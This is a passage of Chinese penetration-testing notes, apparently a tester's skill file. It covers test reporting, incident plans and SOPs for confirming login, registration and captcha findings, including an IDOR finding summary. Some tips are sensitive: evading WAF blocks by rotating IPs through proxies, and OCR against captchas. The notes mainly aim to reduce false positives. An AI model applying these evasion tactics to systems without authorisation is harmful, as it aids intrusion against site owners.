      "steps": ["登录普通账号", "修改userId参数", "成功删除其他用户"],
      "status": "已确认"
    }
  ],
  
  "statistics": {
    "total_requests": 1523,
    "vulnerabilities": {
      "critical": 0,
      "high": 3,
      "medium": 7,
      "low": 5,
      "info": 12
    }
  }
}
```

---

## 九、注意事项与最佳实践

### 9.1 测试原则

1. **授权优先**：确保已获得书面测试授权
2. **数据安全**：不窃取、不破坏、不传播用户数据
3. **流量控制**：避免大流量请求影响业务
4. **及时报告**：发现严重漏洞立即报告，不私自利用
5. **留痕可控**：记录所有测试动作，必要时可回溯

### 9.2 效率提升技巧

1. **工具组合使用**：自动化+手工，扫描器发现+人工验证
2. **积累Payload库**：每次成功绕过的Payload都归档
3. **关注新漏洞**：订阅安全资讯，第一时间测试新CVE
4. **复用测试链路**：相似目标可复用测试脚本
5. **知识沉淀**：每个项目结束后总结经验

### 9.3 常见陷阱规避

1. **蜜罐识别**：异常开放的服务、诱人的漏洞可能是蜜罐
2. **WAF误判**：403可能是WAF拦截，也可能是真的无权限
3. **误报过滤**：扫描器结果必须人工验证，false positive很常见
4. **时间控制**：单个目标不宜过度纠缠，懂得取舍

---

## 十、应急处理预案

### 10.1 触发WAF/IPS时

```
现象：大量403/418响应，IP被封禁

应对：
1. 立即停止自动化扫描
2. 更换IP（代理池/VPS）
3. 降低请求频率
4. 转向手工测试
5. 如有必要，联系厂商说明情况
```

### 10.2 误触发业务异常时

```
现象：测试导致服务报错/宕机

应对：
1. 立即停止所有测试
2. 记录异常时间和操作
3. 联系技术负责人
4. 配合排查问题
5. 提交详细报告
```

### 10.3 发现重大漏洞时

```
定义：可直接获取核心数据、服务器权限的漏洞

处理：
1. 停止深度利用
2. 截图/录屏保留证据
3. 立即报告（私密渠道）
4. 不公开细节
5. 等待厂商修复后再提交完整报告
```

# 安全测试技能 - 误判分析与标准化验证流程
## 编号：hack-skill001
## 日期：2026-06-10

---



额外补充26-6-11
## 一、误判案例复盘

### 场景描述
测试目标 `https://www.***.***` 的登录和注册功能时，出现以下误判：

1. **登录误判**：无 CSRF Token + 空验证码 发送 POST 请求，返回 302 到 `/` 并设置了 Cookie，误认为"登录成功"
2. **注册误判**：无 CSRF Token + 空邀请码 + 空验证码 发送 POST 请求，返回 302 到 `/`，误认为"注册成功"
3. **验证码误判**：未仔细查看页面源码，误以为验证码验证失效

### 实际真相
- 302 到首页 + 设置了 Cookie ≠ 登录成功
- 该 Cookie 是**未认证的游客会话**，访问受限页面（如 `/tasks`）时被重定向到登录页
- 验证码是**图形验证码**（`/captcha` 返回 PNG 图片），空验证码被明确拒绝，提示"验证码错误"

---

## 二、误判的根本原因

| 错误行为 | 根本原因 | 危害 |
|---------|---------|------|
| 将 302 到首页 + 设置 Cookie 等同于"功能正常" | 没有验证 Cookie 的有效性（是否通过认证） | 漏报/误报漏洞 |
| 测试注册后未尝试用新账号登录确认 | 没有闭环验证"注册成功"的真实性 | 误报漏洞 |
| 未查看页面源码确认验证码类型 | 默认假设验证码是文本/逻辑验证码 | 误报漏洞 |
| 单次请求得出结论，未做交叉验证 | 缺乏标准化验证流程 | 整体误判率高 |

### 核心症结
**没有建立「成果验证」思维** —— 任何声称"成功"的操作，都必须有独立的验证步骤来确认其真实性。

---

## 三、标准化验证流程（SOP）

### 3.1 登录验证 SOP

```
[步骤1] 发送登录请求
  → 获取响应（状态码 + Cookie + 重定向）
  
[步骤2] 初步判断
  → 302 到 / 或 /dashboard + 设置了 Cookie → 可能成功（但不确定）
  
[步骤3] ★ 关键验证：用该 Cookie 访问受限页面
  → 访问 /profile / /dashboard / /tasks / /user 等需要认证的页面
  → ✅ 200 正常返回页面内容 → 登录确认成功
  → ❌ 302 到 /login → 登录失败，Cookie 未认证
  
[步骤4] 如果失败，检查因素
  → CSRF Token 是否正确
  → 验证码是否匹配
  → 账号密码是否有效
  → 有无其他校验（如 IP、User-Agent）
```

### 3.2 注册验证 SOP

```
[步骤1] 发送注册请求
  → 获取响应（状态码 + 重定向）
  
[步骤2] 初步判断
  → 302 到 /login 或 / → 可能成功
  
[步骤3] ★ 关键验证：用注册的账号尝试登录
  → 按登录 SOP 执行完整登录 + 受限页面访问
  → ✅ 登录成功且可访问受限页面 → 注册确认成功
  → ❌ 登录失败 → 注册未成功

[注意] 注册成功后通常不会有会话 Cookie，必须重新登录确认
      带 Cookie 的重定向到 / 也可能是单纯的失败响应
```

### 3.3 验证码确认 SOP

```
[步骤1] 查看页面源码
  → 找 <img> 标签中 src 指向 /captcha 或类似路径
  → 找 <input name="captcha"> 标签属性
  → ✅ src="/captcha" + alt="验证码" → 图形验证码
  → ✅ 没有图片标签，纯文本输入 → 可能是逻辑/数学验证码
  → ✅ 没有验证码字段 → 无验证码

[步骤2] 请求验证码接口
  → GET /captcha → 检查 Content-Type
  → ✅ image/png, image/jpeg → 图形验证码
  → ✅ text/plain, application/json → 逻辑验证码
  
[步骤3] 测试空验证码提交
  → 发送空验证码 → 检查错误提示
  → "验证码错误"、"验证码不能为空" → 验证码机制生效
  → 能正常通过 → 验证码机制失效（可能是漏洞）
```

---

## 四、通用的安全测试"三确认"原则

对于任何声称存在漏洞或功能异常的判断，必须执行以下三个确认步骤：

### 第一确认：行为确认
- 请求发送后，服务器是否返回了预期的响应？
- 状态码、响应体、头信息是否符合预期？

### 第二确认：状态确认
- 如果是"登录成功"，Cookie 是否能访问受限页面？
- 如果是"注册成功"，新账号是否能正常登录？
- 如果是"越权成功"，越权后的页面是否真的返回了他人数据？

### 第三确认：排除干扰
- 是否有 CSRF Token 校验？
- 是否有验证码校验？
- 是否有其他隐藏的校验逻辑？
- 响应是正常的业务响应还是错误处理/默认行为？

---

## 五、技术检查清单（Checklist）

在报告任何漏洞或功能缺陷前，依次确认以下项目：

- [ ] 1. 请求是否包含必需的 CSRF Token？（系统有则必须带）
- [ ] 2. 验证码是图形验证码还是逻辑验证码？（查看页面源码）
- [ ] 3. 如果返回 302，重定向的目标合理吗？（/login 表示失败，/ 或 /dashboard 不一定表示成功）
- [ ] 4. Cookie/Token 是否通过了认证？（访问受限页面验证）
- [ ] 5. 注册类操作需要用新账号登录来反向验证
- [ ] 6. 多次测试结果是否一致？（排除网络/缓存干扰）
- [ ] 7. 是否有查看完整的页面 HTML 源码确认表单结构？
- [ ] 8. 是否检查了响应头信息（Set-Cookie、Location 等）？

---

## 六、经验教训总结

### 一次误判 = 一次学习机会

| 教训 | 改进措施 |
|------|---------|
| 302 + Cookie ≠ 认证成功 | 必须用受限页面验证 Cookie 有效性 |
| 不要相信单次请求的结果 | 建立"请求→验证→再确认"的闭环流程 |
| 先看页面源码再下结论 | 页面源码是真相，响应状态码是表象 |
| 验证码要区分类型 | 图形验证码需要 OCR 或人工识别，不能空值绕过 |
| "成功"是动词不是名词 | 任何声称的"成功"都需要行动去证明 |




---


